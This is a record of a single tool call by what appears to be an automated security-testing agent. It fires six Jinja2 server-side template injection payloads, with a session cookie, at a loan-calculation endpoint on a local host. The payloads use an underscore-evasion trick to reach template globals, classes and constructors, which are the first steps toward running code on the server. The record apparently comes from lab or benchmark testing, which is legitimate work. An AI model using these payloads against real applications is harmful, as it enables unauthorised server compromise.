# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":6,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27glo%27~u~u~%27bals%27~u~u))%}","{%set u=lipsum|string|last%}{%print(lipsum|string|last|int)%}","{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27class%27~u~u))%}","{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~%27init%27~u~u))%}","{%set u=lipsum|string|last%}{%print(u~u~%27name%27~u~u|int)%}","{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27doc%27~u~u))%}"]}},"identifier":"ssti_variants_debug"}
```

